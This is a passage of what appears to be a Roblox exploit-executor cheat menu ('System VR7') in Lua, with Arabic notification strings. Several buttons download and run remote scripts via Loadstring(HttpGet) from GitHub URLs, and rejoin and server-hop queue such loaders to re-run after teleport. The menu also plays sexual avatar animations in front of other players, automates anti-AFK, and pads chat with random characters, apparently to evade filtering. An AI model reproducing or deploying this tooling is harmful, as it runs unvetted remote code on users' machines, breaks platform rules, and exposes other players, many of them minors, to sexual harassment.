            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://10714389988"
            local AnimationPairsIterator, AnimationTrackIterator, CurrentAnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local PlayingAnimationTrack
                CurrentAnimationTrack, PlayingAnimationTrack = AnimationPairsIterator(AnimationTrackIterator, CurrentAnimationTrack)
                if CurrentAnimationTrack == nil then
                    break
                end
                if PlayingAnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    PlayingAnimationTrack:Stop()
                else
                    PlayingAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                LoadedAnimationTrack.Priority = Enum.AnimationPriority.Action
                LoadedAnimationTrack.Looped = false
                LoadedAnimationTrack:Play()
                LoadedAnimationTrack.TimePosition = math.max(LoadedAnimationTrack.Length - 1, 0)
                LoadedAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().DoggyAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://13694096724"
            local AnimationIterator, AnimationKey, AnimationValue = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimationTrack
                AnimationValue, CurrentAnimationTrack = AnimationIterator(AnimationKey, AnimationValue)
                if AnimationValue == nil then
                    break
                end
                if CurrentAnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    CurrentAnimationTrack:Stop()
                else
                    CurrentAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                LoadedAnimationTrack.Priority = Enum.AnimationPriority.Action
                LoadedAnimationTrack.Looped = false
                LoadedAnimationTrack:Play()
                LoadedAnimationTrack.TimePosition = 3.45
                LoadedAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().SleepyAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local NewAnimationInstance = Instance.new("Animation")
            NewAnimationInstance.AnimationId = "rbxassetid://10714360343"
            local AnimationPairs, AnimationTrackIterator, AnimationTrackKey = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local PlayingAnimationTrack
                AnimationTrackKey, PlayingAnimationTrack = AnimationPairs(AnimationTrackIterator, AnimationTrackKey)
                if AnimationTrackKey == nil then
                    break
                end
                if PlayingAnimationTrack.Animation.AnimationId ~= NewAnimationInstance.AnimationId then
                    PlayingAnimationTrack:Stop()
                else
                    PlayingAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(NewAnimationInstance)
                LoadedAnimationTrack.Priority = Enum.AnimationPriority.Action
                LoadedAnimationTrack.Looped = false
                LoadedAnimationTrack:Play()
                LoadedAnimationTrack.TimePosition = 0.37
                LoadedAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().HugAnimationR6.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://185299570"
            local AnimationIterator, AnimationTable, AnimationIndex = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimationTrack
                AnimationIndex, CurrentAnimationTrack = AnimationIterator(AnimationTable, AnimationIndex)
                if AnimationIndex == nil then
                    break
                end
                if CurrentAnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    CurrentAnimationTrack:Stop()
                else
                    CurrentAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local NewAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                NewAnimationTrack.Priority = Enum.AnimationPriority.Action
                NewAnimationTrack.Looped = false
                NewAnimationTrack:Play()
                NewAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().BangAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://148840371"
            local AnimationPairs, AnimationIterator, CurrentAnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrackInfo
                CurrentAnimationTrack, AnimationTrackInfo = AnimationPairs(AnimationIterator, CurrentAnimationTrack)
                if CurrentAnimationTrack == nil then
                    break
                end
                if AnimationTrackInfo.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    AnimationTrackInfo:Stop()
                else
                    AnimationTrackInfo:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                LoadedAnimationTrack.Priority = Enum.AnimationPriority.Action
                LoadedAnimationTrack.Looped = true
                LoadedAnimationTrack:Play()
                LoadedAnimationTrack:AdjustSpeed(2.5)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().IllusionAnimationR6.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local DanceAnimation = Instance.new("Animation")
            DanceAnimation.AnimationId = "rbxassetid://215384594"
            local AnimationIterator, AnimationTable, AnimationIndex = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimation
                AnimationIndex, CurrentAnimation = AnimationIterator(AnimationTable, AnimationIndex)
                if AnimationIndex == nil then
                    break
                end
                if CurrentAnimation.Animation.AnimationId ~= DanceAnimation.AnimationId then
                    CurrentAnimation:Stop()
                else
                    CurrentAnimation:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(DanceAnimation)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = true
                LoadedAnimation:Play()
                LoadedAnimation:AdjustSpeed(7)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().FloatingHeadAnimationR6.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local NewAnimation = Instance.new("Animation")
            NewAnimation.AnimationId = "rbxassetid://121572214"
            local AnimationIterator, AnimationTrackIterator, CurrentAnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local PlayingAnimationTrack
                CurrentAnimationTrack, PlayingAnimationTrack = AnimationIterator(AnimationTrackIterator, CurrentAnimationTrack)
                if CurrentAnimationTrack == nil then
                    break
                end
                if PlayingAnimationTrack.Animation.AnimationId ~= NewAnimation.AnimationId then
                    PlayingAnimationTrack:Stop()
                else
                    PlayingAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(NewAnimation)
                LoadedAnimationTrack.Priority = Enum.AnimationPriority.Action
                LoadedAnimationTrack.Looped = false
                LoadedAnimationTrack:Play()
                LoadedAnimationTrack.TimePosition = 1
                LoadedAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().JerkingAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local DanceAnimation1 = Instance.new("Animation")
            DanceAnimation1.AnimationId = "rbxassetid://204292303"
            local DanceAnimation2 = Instance.new("Animation")
            DanceAnimation2.AnimationId = "rbxassetid://181526230"
            local AnimationIterator, AnimationTable, CurrentAnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrack
                CurrentAnimationTrack, AnimationTrack = AnimationIterator(AnimationTable, CurrentAnimationTrack)
                if CurrentAnimationTrack == nil then
                    break
                end
                if AnimationTrack.Animation.AnimationId == DanceAnimation1.AnimationId or AnimationTrack.Animation.AnimationId == DanceAnimation2.AnimationId then
                    AnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                else
                    AnimationTrack:Stop()
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local Humanoid = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid")
                local AnimationTrack1 = Humanoid:LoadAnimation(DanceAnimation1)
                AnimationTrack1.Priority = Enum.AnimationPriority.Action
                AnimationTrack1.Looped = true
                AnimationTrack1:Play(0.1, 1, 3)
                Track1 = Humanoid:LoadAnimation(DanceAnimation2)
                Track1.Priority = Enum.AnimationPriority.Action
                Track1.Looped = true
                Track1:Play(0.1, 1, 1)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().BackpackHeadAnimationR6.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://68339848"
            local AnimationIterator, AnimationTable, AnimationIndex = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimationTrack
                AnimationIndex, CurrentAnimationTrack = AnimationIterator(AnimationTable, AnimationIndex)
                if AnimationIndex == nil then
                    break
                end
                if CurrentAnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    CurrentAnimationTrack:Stop()
                else
                    CurrentAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local NewAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                NewAnimationTrack.Priority = Enum.AnimationPriority.Action
                NewAnimationTrack.Looped = false
                NewAnimationTrack:Play()
                NewAnimationTrack.TimePosition = 1
                NewAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().InsaneAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://33796059"
            local AnimationPairs, AnimationTrackIterator, CurrentAnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrack
                CurrentAnimationTrack, AnimationTrack = AnimationPairs(AnimationTrackIterator, CurrentAnimationTrack)
                if CurrentAnimationTrack == nil then
                    break
                end
                if AnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    AnimationTrack:Stop()
                else
                    AnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = true
                LoadedAnimation:Play()
                LoadedAnimation:AdjustSpeed(10)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().HugButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://10714377090"
            local AnimationIterator, AnimationTable, AnimationKey = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrack
                AnimationKey, AnimationTrack = AnimationIterator(AnimationTable, AnimationKey)
                if AnimationKey == nil then
                    break
                end
                if AnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    AnimationTrack:Stop()
                else
                    AnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = false
                LoadedAnimation:Play()
                LoadedAnimation.TimePosition = 0.48
                LoadedAnimation:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    AntiFlingButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(AntiFlingButton)
        if AntiFlingButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
            _G.AntiFlingToggled = false
        else
            _G.AntiFlingToggled = true
            Loadstring(Game:HttpGet("https://raw.githubusercontent.com/H20CalibreYT/SystemBroken/main/AntiFling"))()
        end
    end)
    local IsGettingUp = false
    AntiChatSpyButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(AntiChatSpyButton)
        if AntiChatSpyButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
            SendNotify("System VR7", "\239\191\189\217\134 \216\167\217\132\217\133\217\133\217\131\217\134 \216\167\217\132\217\133\216\182\216\167\216\175 \217\133\216\167\217\138\217\131\216\180\217\129 \216\168\216\185\216\182 \216\167\217\134\217\136\216\167\216\185 \216\179\217\131\216\177\216\168\216\170\216\167\216\170 \216\167\217\132\216\167\216\186\216\170\216\181\216\167\216\168", 7)
            repeat
                pcall(function()
                    Workspace.FallenPartsDestroyHeight = 0 / 0
                    Character = LocalPlayer.Character
                    local HumanoidInstance = Character
                    if HumanoidInstance then
                        HumanoidInstance = Character:FindFirstChildWhichIsA("Humanoid")
                    end
                    Humanoid = HumanoidInstance
                    local RootPart = Humanoid
                    if RootPart then
                        RootPart = Humanoid.RootPart
                    end
                    RootPart = RootPart
                    if IsRootPartValid() and (Humanoid and (RootPart and not IsGettingUp)) then
                        IsGettingUp = true
                        local TargetCFrame = RootPart.Velocity.Magnitude < 50 and RootPart.CFrame or CurrentCamera.Focus
                        local AntiFlingStartTime = Tick()
                        repeat
                            RootPart.CFrame = CFrame.new(0, - 499, 0) * CFrame.Angles(math.rad(90), 0, 0)
                            RootPart.AssemblyLinearVelocity = Vector3.new()
                            task.wait()
                        until Tick() > AntiFlingStartTime + 1
                        RootPart.AssemblyLinearVelocity = Vector3.new()
                        RootPart.CFrame = TargetCFrame
                        Humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
                        IsGettingUp = false
                    end
                end)
                task.wait()
            until AntiChatSpyButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
            Workspace.FallenPartsDestroyHeight = - 500
        end
    end)
    local IdleConnection = nil
    AntiAFKButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(AntiAFKButton)
        if AntiAFKButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
            IdleConnection:Disconnect()
        else
            IdleConnection = LocalPlayer.Idled:Connect(function()
                local VirtualUserService = Game:GetService("VirtualUser")
                VirtualUserService:CaptureController()
                VirtualUserService:ClickButton2(Vector2.new())
            end)
        end
    end)
    ShadersButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(ShadersButton)
        if ShadersButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
            local ChildrenCollection = LightingService
            local IteratorFunction, ChildTable, CurrentIndex = pairs(ChildrenCollection:GetChildren())
            while true do
                local CurrentChild
                CurrentIndex, CurrentChild = IteratorFunction(ChildTable, CurrentIndex)
                if CurrentIndex == nil then
                    break
                end
                CurrentChild:Destroy()
            end
            LightingService.Brightness = 2
            LightingService.ExposureCompensation = 0
        else
            local SkyInstance = Instance.new("Sky")
            local BloomEffectInstance = Instance.new("BloomEffect")
            local BlurEffectInstance = Instance.new("BlurEffect")
            local ColorCorrectionInstance = Instance.new("ColorCorrectionEffect")
            local SunRaysEffect = Instance.new("SunRaysEffect")
            LightingService.Brightness = 2.25
            LightingService.ExposureCompensation = 0.1
            LightingService.ClockTime = 17.55
            SkyInstance.SkyboxBk = "http://www.roblox.com/asset/?id=144933338"
            SkyInstance.SkyboxDn = "http://www.roblox.com/asset/?id=144931530"
            SkyInstance.SkyboxFt = "http://www.roblox.com/asset/?id=144933262"
            SkyInstance.SkyboxLf = "http://www.roblox.com/asset/?id=144933244"
            SkyInstance.SkyboxRt = "http://www.roblox.com/asset/?id=144933299"
            SkyInstance.SkyboxUp = "http://www.roblox.com/asset/?id=144931564"
            SkyInstance.StarCount = 5000
            SkyInstance.SunAngularSize = 5
            SkyInstance.Parent = LightingService
            BloomEffectInstance.Intensity = 0.3
            BloomEffectInstance.Size = 10
            BloomEffectInstance.Threshold = 0.8
            BloomEffectInstance.Parent = LightingService
            BlurEffectInstance.Size = 5
            BlurEffectInstance.Parent = LightingService
            ColorCorrectionInstance.Brightness = 0
            ColorCorrectionInstance.Contrast = 0.1
            ColorCorrectionInstance.Saturation = 0.25
            ColorCorrectionInstance.TintColor = Color3.fromRGB(255, 255, 255)
            ColorCorrectionInstance.Parent = LightingService
            SunRaysEffect.Intensity = 0.1
            SunRaysEffect.Spread = 0.8
            SunRaysEffect.Parent = LightingService
        end
    end)
    DayButton.MouseButton1Click:Connect(function()
        if ShadersButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(255, 0, 0) then
            SendNotify("System VR7", "\239\191\189\216\172\216\167\216\161\216\167 \217\130\217\133 \216\168\216\167\216\183\217\129\216\167\216\161 \216\167\217\132\216\180\216\167\216\175\216\177", 5)
        else
            Game:GetService("Lighting").ClockTime = 14
        end
    end)
    NightButton.MouseButton1Click:Connect(function()
        if ShadersButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(255, 0, 0) then
            SendNotify("System VR7", "\239\191\189\216\172\216\167\216\161\216\167 \217\130\217\133 \216\168\216\167\216\183\217\129\216\167\216\161 \216\167\217\132\216\180\216\167\216\175\216\177", 5)
        else
            Game:GetService("Lighting").ClockTime = 19
        end
    end)
    InfYieldButton.MouseButton1Click:Connect(function()
        Loadstring(Game:HttpGet("https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source"))()
    end)
    FreeEmotesButton.MouseButton1Click:Connect(function()
        if not ToggleState then
            ToggleState = true
            SendNotify("System VR7", "\239\191\189\216\167\216\177\217\138 \216\170\216\173\217\133\217\138\217\132 \216\167\217\132\216\179\217\131\216\177\216\168\216\170.\nEdited By: Hussien#5033")
            Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Free%20Dances"))()
        end
    end)
    RejoinButton.MouseButton1Click:Connect(function()
        if QueueOnTeleport then
            QueueOnTeleport("loadstring(game:HttpGet(\"https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/VR7-ON-TOP\"))()")
        end
        Game:GetService("TeleportService"):TeleportCancel()
        wait(0.1)
        Game:GetService("TeleportService"):TeleportToPlaceInstance(Game.PlaceId, Game.JobId, LocalPlayer)
    end)
    AdButton.MouseButton1Click:Connect(function()
        SendNotify("System VR7", " \217\132\216\167\217\138\217\136\216\172\216\175 \216\167\216\185\217\132\216\167\217\134 \216\173\216\167\217\132\217\138\216\167\n \216\167\216\176\216\167 \216\170\216\168\217\138 \217\134\216\185\217\132\217\134 \217\132\217\131 \216\170\217\129\216\182\217\132 \216\175\216\179\217\131\217\136\216\177\216\175 VR7", 5)
    end)
    ServerHopButton.MouseButton1Click:Connect(function()
        if QueueOnTeleport then
            QueueOnTeleport("loadstring(game:HttpGet(\"https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/VR7-ON-TOP\"))()")
        end
        local TeleportSettings = {
            MaxStore = 3600,
            CheckInterval = 1,
            TeleportInterval = 1
        }
        local HttpService = Game:GetService("HttpService")
        local TeleportService = Game:GetService("TeleportService")
        local LocalPlayer = Game:GetService("Players").LocalPlayer
        local PlaceId = Game.PlaceId
        local JobId = Game.JobId
        local ServerHopFolderName = "ServerHop"
        local ServerDataFilePath = string.format("%s\\%s.json", ServerHopFolderName, tostring(PlaceId))
        local DefaultServerData = {
            Start = Tick(),
            Jobs = {}
        }
        if not Isfolder(ServerHopFolderName) then
            Makefolder(ServerHopFolderName)
        end
        local StoredServerData
        if Isfile(ServerDataFilePath) then
            StoredServerData = HttpService:JSONDecode(Readfile(ServerDataFilePath))
            if Tick() - StoredServerData.Start >= TeleportSettings.MaxStore then
                StoredServerData = DefaultServerData
            end
        else
            StoredServerData = DefaultServerData
        end
        if not table.find(StoredServerData.Jobs, JobId) then
            table.insert(StoredServerData.Jobs, JobId)
        end
        Writefile(ServerDataFilePath, HttpService:JSONEncode(StoredServerData))
        local NextPageCursor = ""
        local ServerInstances = {}
        while NextPageCursor and (# ServerInstances <= 0 and task.wait(TeleportSettings.CheckInterval / 1000)) do
            local HttpResponse = (Request or HttpService.RequestAsync)({
                Url = "https://games.roblox.com/v1/games/" .. PlaceId .. "/servers/Public?sortOrder=Desc&limit=100&excludeFullGames=true&cursor=" .. NextPageCursor,
                Method = "GET"
            })
            local DecodeSuccess, DecodedData = pcall(function()
                return HttpService:JSONDecode(HttpResponse.Body)
            end)
            if not (DecodeSuccess and (DecodedData and DecodedData.Data)) then
                break
            end
            local DataIterator, CurrentKey, CurrentValue = pairs(DecodedData.Data)
            while true do
                local ServerData
                CurrentValue, ServerData = DataIterator(CurrentKey, CurrentValue)
                if CurrentValue == nil then
                    break
                end
                if Typeof(ServerData) == "table" and (ServerData.ServerId and (tonumber(ServerData.Playing) and (tonumber(ServerData.MaxPlayers) and (ServerData.Playing < ServerData.MaxPlayers and not table.find(StoredServerData.Jobs, ServerData.ServerId))))) then
                    table.insert(ServerInstances, 1, ServerData.ServerId)
                end
            end
            NextPageCursor = DecodedData.NextPageCursor or nil
        end
        while # ServerInstances > 0 and task.wait(TeleportSettings.TeleportInterval / 1000) do
            TeleportService:TeleportToPlaceInstance(PlaceId, ServerInstances[math.random(1, # ServerInstances)], LocalPlayer)
        end
    end)
    ChatBoxInput.FocusLost:Connect(function()
        Send(tostring(GetRandomCharacter() .. " e" .. GetRandomCharacter() .. " e" .. GetRandomCharacter() .. " e " .. ChatBoxInput.Text))
        ChatBoxInput.Text = ""
    end)
    game:GetService("Players").PlayerAdded:Connect(function(PlayerAdded)
        if ChatRepeaterEnabled and PlayerAdded ~= Game:GetService("Players").LocalPlayer then
            local ChattedConnection = PlayerAdded.Chatted:Connect(function(ChatMessage)
                Send(ChatMessage)
            end)
            table.insert(TrackedInstances, ChattedConnection)
        end
    end)
    WhoWeAreButton.MouseButton1Click:Connect(function()
        local LocalPlayer = Game.Players.LocalPlayer
        local ScreenGuiInstance = Instance.new("ScreenGui", LocalPlayer:WaitForChild("PlayerGui"))
        ScreenGuiInstance.ResetOnSpawn = false
        ScreenGuiInstance.IgnoreGuiInset = true
        local CoreGuiDescendantsIterator, CoreGuiDescendantsTable, CurrentDescendantKey = pairs(Game.CoreGui:GetDescendants())
        local DisabledScreens = {}
        while true do
            local CurrentDescendant
            CurrentDescendantKey, CurrentDescendant = CoreGuiDescendantsIterator(CoreGuiDescendantsTable, CurrentDescendantKey)
            if CurrentDescendantKey == nil then
                break
            end
            if CurrentDescendant:IsA("ScreenGui") and (CurrentDescendant ~= ScreenGuiInstance and CurrentDescendant.Enabled) then
                table.insert(DisabledScreens, CurrentDescendant)
                CurrentDescendant.Enabled = false
            end
        end
        local DescendantsIterator, DescendantsTable, CurrentDescendant = pairs(Game.Players.LocalPlayer.PlayerGui:GetDescendants())
        while true do
            local DescendantInstance
            CurrentDescendant, DescendantInstance = DescendantsIterator(DescendantsTable, CurrentDescendant)
            if CurrentDescendant == nil then
                break
            end
            if DescendantInstance:IsA("ScreenGui") and (DescendantInstance ~= ScreenGuiInstance and DescendantInstance.Enabled) then
                table.insert(DisabledScreens, DescendantInstance)
                DescendantInstance.Enabled = false
            end
        end
        local MainFrame = Instance.new("Frame", ScreenGuiInstance)
        MainFrame.Size = UDim2.new(1, 0, 1, 0)
        MainFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
        MainFrame.BorderSizePixel = 0
        MainFrame.ZIndex = 10
        local ContentLabel = Instance.new("TextLabel", MainFrame)
        ContentLabel.Size = UDim2.new(0.8, 0, 0.6, 0)
        ContentLabel.Position = UDim2.new(0.1, 0, 0.2, 0)
        ContentLabel.Text = Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Warn%20Message"))()
        ContentLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
        ContentLabel.TextScaled = true
        ContentLabel.BackgroundTransparency = 1
        ContentLabel.Font = Enum.Font.SourceSansBold
        ContentLabel.TextWrapped = true
        ContentLabel.ZIndex = 11
        local CountdownLabel = Instance.new("TextLabel", MainFrame)
        CountdownLabel.Size = UDim2.new(0.2, 0, 0.1, 0)
        CountdownLabel.Position = UDim2.new(0.05, 0, 0.85, 0)
        CountdownLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
        CountdownLabel.TextScaled = true
        CountdownLabel.BackgroundTransparency = 1
        CountdownLabel.Font = Enum.Font.SourceSansBold
        CountdownLabel.Text = "20"
        CountdownLabel.ZIndex = 12
        for CountdownValue = 20, 0, - 1 do
            CountdownLabel.Text = tostring(CountdownValue)
            wait(1)
        end
        pcall(function()
            ScreenGuiInstance:Destroy()
            local IteratorFunction, TableState, CurrentKey = pairs(DisabledScreens)
            while true do
                local CurrentValue
                CurrentKey, CurrentValue = IteratorFunction(TableState, CurrentKey)
                if CurrentKey == nil then
                    break
                end
                CurrentValue.Enabled = true
            end
        end)
    end)
    PlayersService.PlayerRemoving:Connect(function(LeavingPlayer)
        pcall(function()
            if LeavingPlayer.Name == TargetPlayerName then
                UpdateTarget(nil)
                SendNotify("System VR7", "\239\191\189\217\132\216\167\216\185\216\168 \216\174\216\177\216\172 \216\167\217\136 \216\183\217\132\216\185 \217\136\216\175\216\174\217\132.", 5)
            end
        end)
    end)
    LocalPlayer.CharacterAdded:Connect(function(Character)
        task.wait(GetPing() + 0.1)
        Character:WaitForChild("Humanoid")
        if SavedPosition ~= nil then
            TeleportTO(SavedPosition.X, SavedPosition.Y, SavedPosition.Z, "pos", "safe")
        end
        if ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
            ChangeToggleColor(ToggleButton)
            IsToggleEnabled = false
            FlyPadButton.Visible = false
            KeyDownConnection:Disconnect()
            KeyUpConnection:Disconnect()
            SendNotify("System VR7", "\239\191\189\217\133 \216\167\217\138\217\130\216\167\217\129 \216\167\217\132\216\183\217\138\216\177\216\167\217\134 \216\168\216\179\216\168\216\168 \216\167\217\134\217\131 \217\130\216\175 \217\133\216\170", 5)
        end
    end)
    OpenCloseButton.MouseButton1Click:Connect(function()
        BackgroundImageLabel.Visible = not BackgroundImageLabel.Visible
    end)
